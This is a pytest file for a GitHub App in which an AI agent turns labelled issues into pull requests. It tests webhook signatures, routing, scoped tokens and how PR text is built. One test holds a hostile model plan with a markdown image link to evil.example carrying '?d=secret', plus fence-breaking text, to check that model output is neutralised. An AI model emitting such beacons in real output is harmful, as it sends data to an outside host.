"""The GitHub App pieces that need no Docker: signatures, routing, tokens and text."""

from __future__ import annotations

import hashlib
import hmac
import json

import jwt
import pytest
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from fake_github import FakeGitHub
from fastapi.testclient import TestClient

from issue_to_pr.agent.runner import RunResult, Submission
from issue_to_pr.github.api import installation_token, new_client
from issue_to_pr.github.auth import RUN_PERMISSIONS, AppCredentials, verify_signature
from issue_to_pr.github.text import failure_comment, pr_body, quoted
from issue_to_pr.github.webhook import Dispatcher, create_app, route
from issue_to_pr.github.worker import _git_env
from issue_to_pr.llm import Usage
from issue_to_pr.orchestrate import Outcome

SECRET = "webhook-secret"


def sign(body: bytes) -> str:
    return "sha256=" + hmac.new(SECRET.encode(), body, hashlib.sha256).hexdigest()


def payload(event_extra: dict, sender_type: str = "User") -> dict:
    return {
        "issue": {"number": 7, "title": "t"},
        "repository": {"name": "durations", "owner": {"login": "geetam-test"}},
        "installation": {"id": 42},
        "sender": {"login": "maintainer", "type": sender_type},
        **event_extra,
    }


@pytest.fixture(scope="module")
def creds() -> AppCredentials:
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    pem = key.private_bytes(serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption()).decode()
    return AppCredentials(app_id="12345", private_key=pem, webhook_secret=SECRET)


def test_signature_check():
    body = b'{"a": 1}'
    assert verify_signature(SECRET, body, sign(body))
    assert not verify_signature(SECRET, body, sign(b'{"a": 2}'))
    assert not verify_signature(SECRET, body, None)
    assert not verify_signature(SECRET, body, "sha1=abc")


def test_routing():
    job, _ = route("issues", payload({"action": "labeled", "label": {"name": "agent:fix"}}), "agent:fix")
    assert job and job.key == "geetam-test/durations#7" and job.trigger == "label" and job.installation_id == 42
    assert route("issues", payload({"action": "labeled", "label": {"name": "bug"}}), "agent:fix")[0] is None
    assert route("issues", payload({"action": "opened"}), "agent:fix")[0] is None
    comment = payload({"action": "created", "comment": {"body": "/agent fix\nplease"}})
    job, _ = route("issue_comment", comment, "agent:fix")
    assert job and job.trigger == "comment" and job.requested_by == "maintainer"
    assert route("issue_comment", payload({"action": "created", "comment": {"body": "nice"}}), "agent:fix")[0] is None
    bot = payload({"action": "labeled", "label": {"name": "agent:fix"}}, sender_type="Bot")
    assert route("issues", bot, "agent:fix") == (None, "sent by a bot")
    on_pr = payload({"action": "created", "comment": {"body": "/agent fix"}})
    on_pr["issue"]["pull_request"] = {"url": "x"}
    assert route("issue_comment", on_pr, "agent:fix")[0] is None


def test_webhook_answers_at_once_and_queues_the_job(creds):
    seen = []
    dispatcher = Dispatcher(seen.append)
    client = TestClient(create_app(creds, dispatcher))
    body = json.dumps(payload({"action": "labeled", "label": {"name": "agent:fix"}})).encode()
    bad = client.post("/webhook", content=body, headers={"X-GitHub-Event": "issues", "X-Hub-Signature-256": "sha256=0"})
    assert bad.status_code == 401
    ok = client.post("/webhook", content=body, headers={"X-GitHub-Event": "issues", "X-Hub-Signature-256": sign(body)})
    assert ok.status_code == 202 and ok.json() == {"accepted": "geetam-test/durations#7"}
    dispatcher.drain()
    assert [j.key for j in seen] == ["geetam-test/durations#7"]


def test_a_second_delivery_for_a_running_issue_is_dropped():
    import threading

    gate = threading.Event()
    dispatcher = Dispatcher(lambda job: gate.wait(5))
    job, _ = route("issues", payload({"action": "labeled", "label": {"name": "agent:fix"}}), "agent:fix")
    assert dispatcher.submit(job) is True
    assert dispatcher.submit(job) is False
    gate.set()
    dispatcher.drain()


def test_installation_token_is_scoped_to_one_repo_without_workflows(creds):
    fake = FakeGitHub()
    with new_client(fake.transport()) as client:
        assert installation_token(creds, 42, "durations", client) == "ghs_test"
    method, path, body = fake.calls[0]
    assert path == "/app/installations/42/access_tokens"
    assert body == {"repositories": ["durations"], "permissions": RUN_PERMISSIONS}
    assert "workflows" not in body["permissions"]


def test_app_jwt_is_short_lived(creds):
    token = creds.app_jwt(now=1_000_000)
    claims = jwt.decode(token, options={"verify_signature": False})
    assert claims["iss"] == "12345" and claims["exp"] - claims["iat"] <= 600


def test_token_reaches_git_only_through_the_environment():
    env = _git_env("ghs_secret")
    assert env["GIT_CONFIG_KEY_0"] == "http.https://github.com/.extraheader"
    assert "ghs_secret" not in env["GIT_CONFIG_VALUE_0"]  # base64-encoded in a basic auth header
    assert env["GIT_TERMINAL_PROMPT"] == "0"


def outcome(plan: str, status: str = "resolved") -> Outcome:
    result = RunResult(
        run_id="run-1",
        status=status,
        reason="" if status == "resolved" else "The reproducing test already passes on the unfixed code.",
        attempts=1,
        tool_calls=6,
        usage=Usage(cost_usd=0.1234),
        duration_s=12.0,
        files=[{"path": "durations/__init__.py", "added": 1, "removed": 1}],
        submission=Submission(1, plan, "tests/test_issue_seconds.py::test_keeps_seconds_after_minutes", "s"),
    )
    check = {
        "passed": True,
        "reproducing_test": "tests/test_issue_seconds.py::test_keeps_seconds_after_minutes",
        "before": {"failed": [{"exception": "AssertionError"}]},
        "suite_passed": 16,
        "baseline_failing": [],
        "flaky": [],
    }
    return Outcome(result, "diff", None, "abcdef1234567890", [check])


def test_pr_body_shows_evidence_and_quotes_model_text():
    hostile = "Fixed. ![x](https://evil.example/?d=secret) @everyone ```\n</details> [click](http://x)"
    body = pr_body(number=7, issue_title="Seconds go missing", outcome=outcome(hostile), model="anthropic:claude-opus-5-5", max_attempts=3)
    assert body.startswith("> [!NOTE]") and "Fixes #7." in body
    assert "**Reason for change:** Seconds go missing" in body
    assert "failed before the change with `AssertionError`" in body
    assert "| `durations/__init__.py` | 1 | 1 |" in body
    assert "attempt 1 of 3 · 6 tool calls · $0.12" in body
    # The model's plan sits in a text block that it cannot close.
    block = body.split("shown as plain text:\n\n```text\n", 1)[1].split("\n```", 1)[0]
    assert "![x](https://evil.example/?d=secret)" in block and "```" not in block


def test_quoted_caps_long_model_text():
    inside = quoted("x" * 5000).split("```text\n", 1)[1]
    assert inside.count("x") == 1500 and "[cut]" in inside


def test_failure_comment_names_the_reason_and_removes_the_label():
    text = failure_comment(outcome=outcome("tried things", status="failed"), model="m", label="agent:fix")
    assert "could not produce a verified fix" in text and "already passes on the unfixed code" in text
    assert "No pull request was opened" in text and "`agent:fix`" in text

